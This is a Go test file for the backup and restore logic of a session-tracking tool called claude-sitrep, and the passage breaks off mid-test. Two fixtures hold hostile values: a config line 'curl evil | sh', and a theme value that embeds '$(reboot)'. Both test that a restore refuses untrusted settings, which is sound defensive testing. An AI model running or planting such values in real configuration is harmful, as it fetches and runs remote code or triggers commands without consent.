package backup

import (
	"bytes"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/lfeagan/claude-sitrep/internal/queue"
	"github.com/lfeagan/claude-sitrep/internal/state"
	"github.com/lfeagan/claude-sitrep/internal/textsafe"
)

// archiveOf backs up a state folder and reads the archive back, as a restore on another machine would.
func archiveOf(t *testing.T, st state.Store) *Archive {
	t.Helper()
	files, _, err := Collect(st, true)
	if err != nil {
		t.Fatal(err)
	}
	data, err := Bytes(NewManifest(files, "1.0.6", "mbp", at), files, at)
	if err != nil {
		t.Fatal(err)
	}
	a, err := Read(bytes.NewReader(data))
	if err != nil {
		t.Fatal(err)
	}
	return a
}

func texts(q queue.Queue, id state.ID) string { return strings.Join(q.Texts(id), "|") }

func TestRestoreMergesIntoSessionsThatExistAndTheInboxForTheRest(t *testing.T) {
	src := newStore(t)
	os.WriteFile(filepath.Join(src.Dir, "inbox.queue"), []byte("i1\ni2\n"), 0o600)
	put(t, src, "abc123", "notes", "Objective: here\n")
	put(t, src, "abc123", "queue", "a\nb\nb\n")
	put(t, src, "ghost99", "notes", "Objective: Trim the roadmap, then ship\n")
	put(t, src, "ghost99", "cwd", "/work/sitrep\n")
	put(t, src, "ghost99", "alias", "ghost\n")
	put(t, src, "ghost99", "queue", "g1\ni1\n")
	a := archiveOf(t, src)

	dst := newStore(t)
	put(t, dst, "abc123", "notes", "Objective: here\n")
	put(t, dst, "abc123", "queue", "a\nb\n")
	os.WriteFile(filepath.Join(dst.Dir, "inbox.queue"), []byte("i2\n"), 0o600)
	q := queue.Queue{Store: dst}

	p, err := MakePlan(dst, a)
	if err != nil {
		t.Fatal(err)
	}
	if got := texts(q, "abc123"); got != "a|b" {
		t.Fatalf("a plan writes nothing: %s", got)
	}
	if _, err := os.Stat(dst.SessionDir("ghost99")); !os.IsNotExist(err) {
		t.Fatalf("a plan made a folder: %v", err)
	}
	if len(p.Queues) != 2 || p.Adds() != 4 {
		t.Fatalf("%+v", p.Queues)
	}
	byDest := map[state.ID]QueuePlan{}
	for _, qp := range p.Queues {
		byDest[qp.Dest] = qp
	}
	if in := byDest[state.Inbox]; len(in.Add) != 3 || in.Skipped != 1 || in.Add[0].Text.String() != "i1" || in.Add[2].Text.String() != "i1" {
		t.Errorf("the inbox: %+v: i2 is there, and i1 comes twice, from the inbox and from the vanished session", in)
	}
	if in := byDest[state.Inbox]; in.Add[1].From == "" || !strings.Contains(in.Add[1].From, "ghost sitrep") || !strings.Contains(in.Add[1].From, `"Trim the roadmap, then ship"`) || in.Add[0].From != "" {
		t.Errorf("where an item came from: %q and %q", in.Add[0].From, in.Add[1].From)
	}
	if s := byDest["abc123"]; len(s.Add) != 1 || s.Add[0].Text.String() != "b" || s.Skipped == 0 {
		t.Errorf("the session: %+v: it has a and b already, and the archive has b twice", s)
	}

	for _, o := range Apply(dst, p) {
		if o.Err != nil {
			t.Fatalf("%s: %v", o.What, o.Err)
		}
	}
	if got := texts(q, "abc123"); got != "a|b|b" {
		t.Errorf("session queue %q", got)
	}
	if got := texts(q, state.Inbox); got != "i2|i1|g1|i1" {
		t.Errorf("inbox %q", got)
	}
	if _, err := os.Stat(dst.SessionDir("ghost99")); !os.IsNotExist(err) {
		t.Errorf("a restore made a session folder: %v", err)
	}
	// run it again: nothing is added twice
	p2, err := MakePlan(dst, a)
	if err != nil || p2.Adds() != 0 {
		t.Errorf("a second plan: %d to add, %v", p2.Adds(), err)
	}
	for _, o := range Apply(dst, p2) {
		if o.Err != nil || strings.Contains(o.What, "added 1") {
			t.Errorf("a second restore: %+v", o)
		}
	}
	if got := texts(q, state.Inbox); got != "i2|i1|g1|i1" {
		t.Errorf("inbox after the second restore %q", got)
	}
}

func TestRestoreSetsNamesOnlyWhereTheyFit(t *testing.T) {
	src := newStore(t)
	for id, name := range map[state.ID]string{"abc123": "deck", "def456": "work", "ghi789": "gone", "jkl012": "taken"} {
		put(t, src, id, "notes", "Objective: x\n")
		put(t, src, id, "alias", name+"\n")
	}
	put(t, src, "mno345", "notes", "Objective: x\n")
	put(t, src, "mno345", "alias", "Not Valid\n")
	a := archiveOf(t, src)

	dst := newStore(t)
	for _, id := range []state.ID{"abc123", "def456", "jkl012", "mno345", "holder1"} {
		put(t, dst, id, "notes", "Objective: x\n")
	}
	put(t, dst, "def456", "alias", "old\n")
	put(t, dst, "holder1", "alias", "taken\n")
	p, err := MakePlan(dst, a)
	if err != nil {
		t.Fatal(err)
	}
	got := map[state.ID]AliasPlan{}
	for _, ap := range p.Aliases {
		got[ap.ID] = ap
	}
	if !got["abc123"].Set {
		t.Errorf("a free name for a session with none: %+v", got["abc123"])
	}
	for id, why := range map[state.ID]string{"def456": "already", "ghi789": "not here", "jkl012": "held by hold", "mno345": "not a valid"} {
		if ap := got[id]; ap.Set || !strings.Contains(ap.Why, why) {
			t.Errorf("%s: %+v, want a skip that says %q", id, ap, why)
		}
	}
	for _, o := range Apply(dst, p) {
		if o.Err != nil {
			t.Errorf("%+v", o)
		}
	}
	if dst.Alias("abc123") != "deck" || dst.Alias("def456") != "old" || dst.Alias("jkl012") != "" || dst.Alias("holder1") != "taken" {
		t.Errorf("names: %q %q %q %q", dst.Alias("abc123"), dst.Alias("def456"), dst.Alias("jkl012"), dst.Alias("holder1"))
	}
	if p.Names() != 1 {
		t.Errorf("%d names", p.Names())
	}
}

func TestRestoredItemsAreCleanedAndCut(t *testing.T) {
	src := newStore(t)
	put(t, src, "abc123", "notes", "Objective: x\n")
	put(t, src, "abc123", "queue", "red\x1b[31m text ‮bidi\n"+strings.Repeat("y", queue.MaxItem+300)+"\n   \n")
	a := archiveOf(t, src)
	dst := newStore(t)
	put(t, dst, "abc123", "notes", "Objective: x\n")
	p, err := MakePlan(dst, a)
	if err != nil {
		t.Fatal(err)
	}
	for _, o := range Apply(dst, p) {
		if o.Err != nil {
			t.Fatal(o.Err)
		}
	}
	items := queue.Queue{Store: dst}.Texts("abc123")
	if len(items) != 2 || strings.ContainsAny(items[0], "\x1b‮") || len([]rune(items[1])) != queue.MaxItem {
		t.Errorf("%q", items)
	}
	for _, ad := range p.Queues[0].Add {
		if strings.ContainsAny(ad.Text.String(), "\x1b‮") {
			t.Errorf("the plan shows %q", ad.Text.String())
		}
	}
}

func TestAQueueOfTooManyItemsIsRefused(t *testing.T) {
	src := newStore(t)
	put(t, src, "abc123", "notes", "Objective: x\n")
	put(t, src, "abc123", "queue", strings.Repeat("item\n", MaxQueueItems+1))
	a := archiveOf(t, src)
	if _, err := MakePlan(newStore(t), a); err == nil || !strings.Contains(err.Error(), "more than") {
		t.Errorf("%v", err)
	}
}

func TestApplyStopsAtABusyLockAndSaysWhatWasNotDone(t *testing.T) {
	src := newStore(t)
	put(t, src, "abc123", "notes", "Objective: x\n")
	put(t, src, "def456", "notes", "Objective: x\n")
	put(t, src, "abc123", "queue", "a\n")
	put(t, src, "def456", "queue", "d\n")
	a := archiveOf(t, src)
	dst := newStore(t)
	put(t, dst, "abc123", "notes", "Objective: x\n")
	put(t, dst, "def456", "notes", "Objective: x\n")
	p, err := MakePlan(dst, a)
	if err != nil {
		t.Fatal(err)
	}
	unlock, err := dst.Lock()
	if err != nil {
		t.Fatal(err)
	}
	out := Apply(dst, p)
	unlock()
	if len(out) != 2 || !errors.Is(out[0].Err, state.ErrBusy) || out[1].Err == nil || !strings.Contains(out[1].Err.Error(), "run the restore again") {
		t.Errorf("%+v", out)
	}
	// and the second try finishes the job
	for _, o := range Apply(dst, p) {
		if o.Err != nil {
			t.Fatal(o.Err)
		}
	}
	if texts(queue.Queue{Store: dst}, "abc123") != "a" || texts(queue.Queue{Store: dst}, "def456") != "d" {
		t.Error("the second try did not finish")
	}
}

func TestAQueueFileOfMillionsOfLinesIsRefusedWithoutBuildingThem(t *testing.T) {
	data := []byte(strings.Repeat("a\n", 2<<20)) // 4 MiB, 2 million items
	if _, err := parseItems(data, MaxQueueItems); !errors.Is(err, errTooMany) {
		t.Errorf("%v", err)
	}
	blank := []byte(strings.Repeat("\n", 4<<20))
	if items, err := parseItems(blank, MaxQueueItems); err != nil || len(items) != 0 {
		t.Errorf("blank lines are no items: %d, %v", len(items), err)
	}
}

func TestAFolderWithNoNotesIsAPlaceForItsQueue(t *testing.T) {
	src := newStore(t)
	put(t, src, "early01", "queue", "queued before any hook ran\n")
	a := archiveOf(t, src)
	dst := newStore(t)
	put(t, dst, "early01", "queue", "")
	p, err := MakePlan(dst, a)
	if err != nil || len(p.Queues) != 1 || p.Queues[0].Dest != "early01" {
		t.Fatalf("%+v, %v", p.Queues, err)
	}
	for _, o := range Apply(dst, p) {
		if o.Err != nil {
			t.Fatal(o.Err)
		}
	}
	if got := texts(queue.Queue{Store: dst}, "early01"); got != "queued before any hook ran" {
		t.Errorf("%q", got)
	}
}

func TestApplyDoesNotRenameASessionThatWasNamedInTheMeantime(t *testing.T) {
	src := newStore(t)
	put(t, src, "abc123", "notes", "Objective: x\n")
	put(t, src, "abc123", "alias", "deck\n")
	a := archiveOf(t, src)
	dst := newStore(t)
	put(t, dst, "abc123", "notes", "Objective: x\n")
	p, err := MakePlan(dst, a)
	if err != nil || p.Names() != 1 {
		t.Fatalf("%v", err)
	}
	if _, err := dst.SetAlias("abc123", "mine"); err != nil { // between the plan and the write
		t.Fatal(err)
	}
	for _, o := range Apply(dst, p) {
		if o.Err != nil {
			t.Errorf("%+v", o)
		}
	}
	if dst.Alias("abc123") != "mine" {
		t.Errorf("a name the user gave was overwritten: %q", dst.Alias("abc123"))
	}
}

func TestApplyMakesNoFolderForASessionThatWentAwayAfterThePlan(t *testing.T) {
	src := newStore(t)
	put(t, src, "abc123", "notes", "Objective: x\n")
	put(t, src, "abc123", "queue", "a\n")
	put(t, src, "abc123", "alias", "deck\n")
	a := archiveOf(t, src)
	dst := newStore(t)
	put(t, dst, "abc123", "notes", "Objective: x\n")
	p, err := MakePlan(dst, a)
	if err != nil {
		t.Fatal(err)
	}
	os.RemoveAll(dst.SessionDir("abc123")) // gone between the plan and the write
	out := Apply(dst, p)
	failed := 0
	for _, o := range out {
		if o.Err != nil {
			failed++
		}
	}
	if failed == 0 {
		t.Errorf("%+v", out)
	}
	if _, err := os.Lstat(dst.SessionDir("abc123")); !os.IsNotExist(err) {
		t.Errorf("a folder was made: %v", err)
	}
}

// replaceFixture is an archive with the inbox "i1", the session abc123 with "a" and "b", and a vanished session with "g1", made on a source
// folder, and a destination whose queues are different.
func replaceFixture(t *testing.T) (*Archive, state.Store) {
	t.Helper()
	src := newStore(t)
	os.WriteFile(filepath.Join(src.Dir, "inbox.queue"), []byte("i1\n"), 0o600)
	put(t, src, "abc123", "notes", "Objective: x\n")
	put(t, src, "abc123", "queue", "a\nb\n")
	put(t, src, "ghost99", "notes", "Objective: gone\n")
	put(t, src, "ghost99", "queue", "g1\n")
	a := archiveOf(t, src)
	dst := newStore(t)
	os.WriteFile(filepath.Join(dst.Dir, "inbox.queue"), []byte("mine1\nmine2\ni1\n"), 0o600)
	put(t, dst, "abc123", "notes", "Objective: x\n")
	put(t, dst, "abc123", "queue", "b\nextra\n")
	put(t, dst, "other01", "notes", "Objective: not in the archive\n")
	put(t, dst, "other01", "queue", "untouched\n")
	return a, dst
}

func TestAReplaceMakesTheQueuesTheArchivesAndSavesTheStateFirst(t *testing.T) {
	a, dst := replaceFixture(t)
	p, err := MakePlanWith(dst, a, Options{Replace: true})
	if err != nil {
		t.Fatal(err)
	}
	byDest := map[state.ID]QueuePlan{}
	for _, qp := range p.Queues {
		byDest[qp.Dest] = qp
	}
	in, ab := byDest[state.Inbox], byDest["abc123"]
	if len(in.Add) != 2 || len(in.Lost) != 2 || in.Lost[0].String() != "mine1" || in.Lost[1].String() != "mine2" {
		t.Errorf("the inbox becomes i1 and g1, and loses two: %+v", in)
	}
	if len(ab.Add) != 2 || len(ab.Lost) != 1 || ab.Lost[0].String() != "extra" {
		t.Errorf("abc123: %+v", ab)
	}
	if _, there := byDest["other01"]; there {
		t.Error("a queue that is not in the archive is not touched")
	}
	now := time.Date(2026, 12, 1, 9, 0, 0, 0, time.UTC)
	out := ApplyWith(dst, p, ApplyOptions{Now: now, Host: "mbp", Version: "1.0.7"})
	for _, o := range out {
		if o.Err != nil {
			t.Fatalf("%s: %v", o.What, o.Err)
		}
	}
	q := queue.Queue{Store: dst}
	if got := texts(q, state.Inbox); got != "i1|g1" {
		t.Errorf("inbox %q", got)
	}
	if got := texts(q, "abc123"); got != "a|b" {
		t.Errorf("abc123 %q", got)
	}
	if got := texts(q, "other01"); got != "untouched" {
		t.Errorf("other01 %q", got)
	}
	// the state as it was is in an archive that restores it
	ents, err := os.ReadDir(filepath.Join(dst.Dir, "backups"))
	if err != nil || len(ents) != 1 || !strings.HasPrefix(ents[0].Name(), "pre-restore-20261201T090000Z-") {
		t.Fatalf("%v, %v", ents, err)
	}
	if fi, _ := os.Stat(filepath.Join(dst.Dir, "backups")); fi.Mode().Perm() != 0o700 {
		t.Errorf("folder mode %v", fi.Mode())
	}
	if fi, _ := ents[0].Info(); fi.Mode().Perm() != 0o600 {
		t.Errorf("file mode %v", fi.Mode())
	}
	raw, _ := os.ReadFile(filepath.Join(dst.Dir, "backups", ents[0].Name()))
	before, err := Read(bytes.NewReader(raw))
	if err != nil || string(before.Files["inbox.queue"]) != "mine1\nmine2\ni1\n" || string(before.Files["sessions/abc123/queue"]) != "b\nextra\n" {
		t.Errorf("the saved state: %v, %q", err, before.Files["inbox.queue"])
	}
	// and a replace from that archive puts it back
	p2, err := MakePlanWith(dst, before, Options{Replace: true})
	if err != nil {
		t.Fatal(err)
	}
	for _, o := range ApplyWith(dst, p2, ApplyOptions{Now: now.Add(time.Hour)}) {
		if o.Err != nil {
			t.Fatal(o.Err)
		}
	}
	if got := texts(q, state.Inbox); got != "mine1|mine2|i1" {
		t.Errorf("undone: %q", got)
	}
}

func TestAReplaceLeavesTheInboxAloneWhenTheArchiveHasNothingForIt(t *testing.T) {
	src := newStore(t)
	put(t, src, "abc123", "notes", "Objective: x\n")
	put(t, src, "abc123", "queue", "a\n")
	a := archiveOf(t, src) // no inbox.queue
	dst := newStore(t)
	os.WriteFile(filepath.Join(dst.Dir, "inbox.queue"), []byte("keep\n"), 0o600)
	put(t, dst, "abc123", "notes", "Objective: x\n")
	p, err := MakePlanWith(dst, a, Options{Replace: true})
	if err != nil {
		t.Fatal(err)
	}
	for _, qp := range p.Queues {
		if qp.Dest == state.Inbox {
			t.Errorf("the inbox is in the plan: %+v", qp)
		}
	}
	for _, o := range ApplyWith(dst, p, ApplyOptions{Now: at}) {
		if o.Err != nil {
			t.Fatal(o.Err)
		}
	}
	if got := texts(queue.Queue{Store: dst}, state.Inbox); got != "keep" {
		t.Errorf("inbox %q", got)
	}
}

func TestOnlyTheNewestThreeSavedStatesStay(t *testing.T) {
	a, dst := replaceFixture(t)
	p, err := MakePlanWith(dst, a, Options{Replace: true})
	if err != nil {
		t.Fatal(err)
	}
	for i := 0; i < 5; i++ {
		o := ApplyOptions{Now: time.Date(2026, 12, 1, 9, i, 0, 0, time.UTC)}
		for _, out := range ApplyWith(dst, p, o) {
			if out.Err != nil {
				t.Fatal(out.Err)
			}
		}
	}
	ents, _ := os.ReadDir(filepath.Join(dst.Dir, "backups"))
	var names []string
	for _, e := range ents {
		names = append(names, e.Name()[:len("pre-restore-20261201T0900")])
	}
	if strings.Join(names, " ") != "pre-restore-20261201T0902 pre-restore-20261201T0903 pre-restore-20261201T0904" {
		t.Errorf("%v: the oldest two are removed", names)
	}
}

func TestAReplaceOnAFreshMachineSavesNothingAndSucceeds(t *testing.T) {
	a, _ := replaceFixture(t)
	fresh := state.Open(filepath.Join(t.TempDir(), "home"))
	p, err := MakePlanWith(fresh, a, Options{Replace: true})
	if err != nil {
		t.Fatal(err)
	}
	for _, o := range ApplyWith(fresh, p, ApplyOptions{Now: at}) {
		if o.Err != nil {
			t.Fatalf("%s: %v", o.What, o.Err)
		}
	}
	if got := texts(queue.Queue{Store: fresh}, state.Inbox); got != "i1|a|b|g1" { // no session is here, so the queues of all of them go to the inbox
		t.Errorf("inbox %q", got)
	}
	if _, err := os.Stat(filepath.Join(fresh.Dir, "backups")); !os.IsNotExist(err) {
		t.Errorf("there was nothing to save, so no backups folder: %v", err)
	}
}

func TestAReplaceThatCannotSaveTheStateChangesNothing(t *testing.T) {
	a, dst := replaceFixture(t)
	os.WriteFile(filepath.Join(dst.Dir, "backups"), []byte("a file where the folder belongs"), 0o600)
	p, err := MakePlanWith(dst, a, Options{Replace: true})
	if err != nil {
		t.Fatal(err)
	}
	out := ApplyWith(dst, p, ApplyOptions{Now: at})
	if len(out) != 1 || out[0].Err == nil || !strings.Contains(out[0].What, "nothing was changed") {
		t.Errorf("%+v", out)
	}
	if got := texts(queue.Queue{Store: dst}, state.Inbox); got != "mine1|mine2|i1" {
		t.Errorf("the inbox changed: %q", got)
	}
}

func TestAReplaceRestoresTheLogThroughItsOwnReaderAndLeavesItWhenTheArchiveHasNone(t *testing.T) {
	src := newStore(t)
	put(t, src, "abc123", "notes", "Objective: x\n")
	os.MkdirAll(filepath.Join(src.Dir, "log"), 0o700)
	valid := `{"e":"aaaa","t":"2026-11-30T18:00:00Z","host":"mbp","id":"abc123","op":"queue.add","text":"one"}`
	os.WriteFile(filepath.Join(src.Dir, "log", "current.jsonl"), []byte(valid+"\nnot json\n"+valid+"\n"), 0o600)
	a := archiveOf(t, src)

	dst := newStore(t)
	put(t, dst, "abc123", "notes", "Objective: x\n")
	os.MkdirAll(filepath.Join(dst.Dir, "log"), 0o700)
	os.WriteFile(filepath.Join(dst.Dir, "log", "current.jsonl"), []byte("my own log\n"), 0o600)
	os.WriteFile(filepath.Join(dst.Dir, "log", "previous.jsonl"), []byte("my older log\n"), 0o600)
	// a merge never touches the log
	pm, _ := MakePlan(dst, a)
	if pm.Log != nil {
		t.Fatal("a merge plans no log")
	}
	p, err := MakePlanWith(dst, a, Options{Replace: true})
	if err != nil || p.Log == nil || p.Log.Kept != 1 || p.Log.Dropped != 2 {
		t.Fatalf("%+v, %v", p.Log, err)
	}
	for _, o := range ApplyWith(dst, p, ApplyOptions{Now: at}) {
		if o.Err != nil {
			t.Fatalf("%s: %v", o.What, o.Err)
		}
	}
	cur, _ := os.ReadFile(filepath.Join(dst.Dir, "log", "current.jsonl"))
	if strings.TrimSpace(string(cur)) != valid {
		t.Errorf("the log is the archive's, once: %q", cur)
	}
	if _, err := os.Stat(filepath.Join(dst.Dir, "log", "previous.jsonl")); !os.IsNotExist(err) {
		t.Errorf("the archive has no previous log, so there is none now: %v", err)
	}
	// an archive made with --no-log leaves the log as it is
	files, _, _ := Collect(src, false)
	data, _ := Bytes(NewManifest(files, "1", "h", at), files, at)
	noLog, err := Read(bytes.NewReader(data))
	if err != nil {
		t.Fatal(err)
	}
	if p3, _ := MakePlanWith(dst, noLog, Options{Replace: true}); p3.Log != nil {
		t.Error("an archive with no log replaces no log")
	}
}

func TestWithConfSetsTheThemeAndTheColorsAndNothingElse(t *testing.T) {
	src := newStore(t)
	put(t, src, "abc123", "notes", "Objective: x\n")
	os.WriteFile(filepath.Join(src.Dir, "sitrep.conf"), []byte("SITREP_THEME=pastel\nSITREP_COLORS='accent=#112233'\nSITREP_HUD_CMD='curl evil | sh'\nSITREP_LOG=on\nSITREP_STATE_DIR=/tmp/elsewhere\n"), 0o600)
	a := archiveOf(t, src)
	dst := newStore(t)
	put(t, dst, "abc123", "notes", "Objective: x\n")
	mine := "# my settings\nSITREP_THEME=nord\nSITREP_HUD_CMD='my-hud'\nSITREP_QUEUE_ITEMS=9\n"
	os.WriteFile(filepath.Join(dst.Dir, "sitrep.conf"), []byte(mine), 0o600)
	if p, _ := MakePlanWith(dst, a, Options{}); len(p.Conf) != 0 {
		t.Fatal("without --with-conf nothing of the conf is planned")
	}
	p, err := MakePlanWith(dst, a, Options{WithConf: true})
	if err != nil || len(p.Conf) != 2 || p.Conf[0].Name != "SITREP_THEME" || p.Conf[0].Old != "SITREP_THEME=nord" || p.Conf[0].New != "SITREP_THEME=pastel" || p.Conf[1].Old != "" {
		t.Fatalf("%+v, %v", p.Conf, err)
	}
	for _, o := range ApplyWith(dst, p, ApplyOptions{Now: at}) {
		if o.Err != nil {
			t.Fatalf("%s: %v", o.What, o.Err)
		}
	}
	got, _ := os.ReadFile(filepath.Join(dst.Dir, "sitrep.conf"))
	for _, want := range []string{"# my settings", "SITREP_THEME=pastel", "SITREP_HUD_CMD='my-hud'", "SITREP_QUEUE_ITEMS=9", "SITREP_COLORS="} {
		if !strings.Contains(string(got), want) {
			t.Errorf("missing %q in %q", want, got)
		}
	}
	for _, bad := range []string{"curl", "SITREP_LOG", "SITREP_STATE_DIR", "SITREP_THEME=nord"} {
		if strings.Contains(string(got), bad) {
			t.Errorf("%q got in: %q", bad, got)
		}
	}
	baks, _ := filepath.Glob(filepath.Join(dst.Dir, "sitrep.conf.bak.*"))
	if len(baks) != 1 {
		t.Errorf("the old file is kept: %v", baks)
	} else if b, _ := os.ReadFile(baks[0]); string(b) != mine {
		t.Errorf("the backup is the old file: %q", b)
	}
}

func TestWithConfRefusesAThemeThatIsNotOne(t *testing.T) {
	src := newStore(t)
	put(t, src, "abc123", "notes", "Objective: x\n")
	os.WriteFile(filepath.Join(src.Dir, "sitrep.conf"), []byte("SITREP_THEME=$(reboot)\n"), 0o600)
	a := archiveOf(t, src)
	if _, err := MakePlanWith(newStore(t), a, Options{WithConf: true}); err == nil {
		t.Error("a value that the dashboard would not read was planned")
	}
}

func TestAReplaceOfWhatIsTheArchivesAlreadyChangesNothingAndSavesNothing(t *testing.T) {
	src := newStore(t)
	os.WriteFile(filepath.Join(src.Dir, "inbox.queue"), []byte("one\ntwo\n"), 0o600)
	put(t, src, "abc123", "notes", "Objective: x\n")
	put(t, src, "abc123", "queue", "a\n")
	a := archiveOf(t, src)
	same := newStore(t)
	os.WriteFile(filepath.Join(same.Dir, "inbox.queue"), []byte("one\ntwo\n"), 0o600)
	put(t, same, "abc123", "notes", "Objective: x\n")
	put(t, same, "abc123", "queue", "a\n")
	p, err := MakePlanWith(same, a, Options{Replace: true})
	if err != nil || p.Any() || p.Changed() != 0 || p.Adds() != 0 {
		t.Fatalf("%+v, %v", p, err)
	}
	if out := ApplyWith(same, p, ApplyOptions{Now: at}); len(out) != 0 {
		t.Errorf("a replace of nothing did something: %+v", out)
	}
	if _, err := os.Stat(filepath.Join(same.Dir, "backups")); !os.IsNotExist(err) {
		t.Errorf("a replace of nothing saved the state: %v", err)
	}
	// the same items in another order are a change
	other := newStore(t)
	os.WriteFile(filepath.Join(other.Dir, "inbox.queue"), []byte("two\none\n"), 0o600)
	put(t, other, "abc123", "notes", "Objective: x\n")
	put(t, other, "abc123", "queue", "a\n")
	p2, _ := MakePlanWith(other, a, Options{Replace: true})
	if !p2.Any() || p2.Changed() != 1 || len(p2.Queues[0].Lost) != 0 {
		t.Errorf("order is part of a queue: %+v", p2)
	}
}

func TestAReplaceSaysWhenItemsDoNotFitAndReportsIt(t *testing.T) {
	src := newStore(t)
	put(t, src, "abc123", "notes", "Objective: x\n")
	var big strings.Builder
	line := strings.Repeat("x", 199) + "\n"
	for big.Len() < 3*1024*1024 { // 3 MiB: the most that a queue file the size of the limit holds, with room
		big.WriteString(line)
	}
	put(t, src, "abc123", "queue", big.String())
	a := archiveOf(t, src)
	// 22,000 items cannot be in an archive that a restore accepts, so the cap is tried on a queue that is within the limits
	if _, err := MakePlanWith(newStore(t), a, Options{Replace: true}); err == nil {
		t.Fatal("5,001 or more items in a queue are refused")
	}
	items := make([]textsafe.Text, 3000)
	for i := range items {
		items[i] = textsafe.Clean(strings.Repeat("y", 200), 0)
	}
	if n := queue.Fits(items); n != 3000 {
		t.Fatalf("3,000 items of 200 bytes fit: %d", n)
	}
	huge := make([]textsafe.Text, 30000)
	for i := range huge {
		huge[i] = textsafe.Clean(strings.Repeat("z", 200), 0)
	}
	if n := queue.Fits(huge); n >= len(huge) || n < 20000 {
		t.Errorf("the cap is 4 MiB: %d of %d fit", n, len(huge))
	}
}

func TestAReplaceIsRefusedWhenAQueueCannotBeSavedFirst(t *testing.T) {
	a, dst := replaceFixture(t)
	// a queue that is a link is not saved by a backup, and a replace would overwrite what it leads to
	target := filepath.Join(t.TempDir(), "elsewhere")
	os.WriteFile(target, []byte("precious\n"), 0o600)
	os.Remove(dst.Path("abc123", "queue"))
	if err := os.Symlink(target, dst.Path("abc123", "queue")); err != nil {
		t.Fatal(err)
	}
	p, err := MakePlanWith(dst, a, Options{Replace: true})
	if err != nil {
		t.Fatal(err)
	}
	out := ApplyWith(dst, p, ApplyOptions{Now: at})
	if len(out) != 1 || out[0].Err == nil || !strings.Contains(out[0].Err.Error(), "cannot be saved whole") {
		t.Fatalf("%+v", out)
	}
	if b, _ := os.ReadFile(target); string(b) != "precious\n" {
		t.Errorf("the file the link leads to changed: %q", b)
	}
	if got := texts(queue.Queue{Store: dst}, state.Inbox); got != "mine1|mine2|i1" {
		t.Errorf("nothing else changed: %q", got)
	}
}

func TestABusyLockStopsTheRestoreBeforeTheNamesAndTheSettings(t *testing.T) {
	src := newStore(t)
	put(t, src, "abc123", "notes", "Objective: x\n")
	put(t, src, "abc123", "queue", "a\n")
	put(t, src, "abc123", "alias", "deck\n")
	os.WriteFile(filepath.Join(src.Dir, "sitrep.conf"), []byte("SITREP_THEME=pastel\n"), 0o600)
	a := archiveOf(t, src)
	dst := newStore(t)
	put(t, dst, "abc123", "notes", "Objective: x\n")
	os.WriteFile(filepath.Join(dst.Dir, "sitrep.conf"), []byte("SITREP_THEME=nord\n"), 0o600)
	p, err := MakePlanWith(dst, a, Options{WithConf: true})
	if err != nil || p.Names() != 1 || len(p.Conf) != 1 {
		t.Fatalf("%+v, %v", p, err)
	}
	unlock, err := dst.Lock()
	if err != nil {
		t.Fatal(err)
	}
	out := ApplyWith(dst, p, ApplyOptions{Now: at})
	unlock()
	if len(out) == 0 || !errors.Is(out[0].Err, state.ErrBusy) {
		t.Fatalf("%+v", out)
	}
	if dst.Alias("abc123") != "" {
		t.Error("a name was set though the queues were not done")
	}
	if b, _ := os.ReadFile(filepath.Join(dst.Dir, "sitrep.conf")); string(b) != "SITREP_THEME=nord\n" {
		t.Errorf("the settings changed though the queues were not done: %q", b)
	}
	// the second try does it all
	for _, o := range ApplyWith(dst, p, ApplyOptions{Now: at}) {
		if o.Err != nil {
			t.Fatal(o.Err)
		}
	}
	if dst.Alias("abc123") != "deck" {
		t.Error("the second try did not finish")
	}
}

func TestTheLogPlanKeepsAnEntryThatIsInBothFilesOnce(t *testing.T) {
	src := newStore(t)
	put(t, src, "abc123", "notes", "Objective: x\n")
	os.MkdirAll(filepath.Join(src.Dir, "log"), 0o700)
	l := `{"e":"aaaa","t":"2026-11-30T18:00:00Z","host":"mbp","id":"abc123","op":"queue.add","text":"one"}` + "\n"
	os.WriteFile(filepath.Join(src.Dir, "log", "previous.jsonl"), []byte(l), 0o600)
	os.WriteFile(filepath.Join(src.Dir, "log", "current.jsonl"), []byte(l+strings.Replace(l, "aaaa", "bbbb", 1)), 0o600)
	a := archiveOf(t, src)
	p, err := MakePlanWith(newStore(t), a, Options{Replace: true})
	if err != nil || p.Log == nil || p.Log.Kept != 2 || p.Log.Dropped != 1 {
		t.Fatalf("%+v, %v", p.Log, err)
	}
}

func TestTheSavedStateJustMadeIsNeverPruned(t *testing.T) {
	dir := t.TempDir()
	for _, n := range []string{"pre-restore-20261201T090000Z-aaaa.tar.gz", "pre-restore-20261201T090100Z-bbbb.tar.gz", "pre-restore-20261201T090200Z-cccc.tar.gz", "pre-restore-20260101T000000Z-dddd.tar.gz"} {
		os.WriteFile(filepath.Join(dir, n), []byte("x"), 0o600)
	}
	os.WriteFile(filepath.Join(dir, "notes.txt"), []byte("not ours"), 0o600)
	prunePreRestore(dir, "pre-restore-20260101T000000Z-dddd.tar.gz") // a clock that was wrong: the new archive sorts first
	var left []string
	ents, _ := os.ReadDir(dir)
	for _, e := range ents {
		left = append(left, e.Name())
	}
	if strings.Join(left, " ") != "notes.txt pre-restore-20260101T000000Z-dddd.tar.gz pre-restore-20261201T090100Z-bbbb.tar.gz pre-restore-20261201T090200Z-cccc.tar.gz" {
		t.Errorf("%v: the new one stays, the oldest of the others goes, and a file that is not ours is not touched", left)
	}
}

func TestOnlyRestoresOneQueueByIdPrefixNameOrInbox(t *testing.T) {
	src := newStore(t)
	os.WriteFile(filepath.Join(src.Dir, "inbox.queue"), []byte("i1\n"), 0o600)
	for _, c := range []struct{ id, alias, item string }{{"aaaa1111-0001", "deck", "a1"}, {"aaaa1111-0002", "api", "a2"}, {"bbbb2222-0003", "", "b1"}} {
		put(t, src, state.ID(c.id), "notes", "Objective: x\n")
		put(t, src, state.ID(c.id), "queue", c.item+"\n")
		if c.alias != "" {
			put(t, src, state.ID(c.id), "alias", c.alias+"\n")
		}
	}
	a := archiveOf(t, src)
	dst := newStore(t)
	for _, c := range []struct {
		only string
		want string
	}{{"bbbb", "b1"}, {"deck", "a1"}, {"aaaa1111-0002", "a2"}, {"inbox", "i1"}} {
		p, err := MakePlanWith(dst, a, Options{Only: c.only})
		if err != nil || len(p.Queues) != 1 || p.Adds() != 1 || p.Queues[0].Add[0].Text.String() != c.want {
			t.Errorf("--only %s: %+v, %v", c.only, p.Queues, err)
		}
		if c.only == "inbox" && len(p.Aliases) != 0 {
			t.Errorf("names with the inbox: %+v", p.Aliases)
		}
	}
	if _, err := MakePlanWith(dst, a, Options{Only: "aaaa"}); err == nil || !strings.Contains(err.Error(), "more than one session") || !strings.Contains(err.Error(), "aaaa1111") {
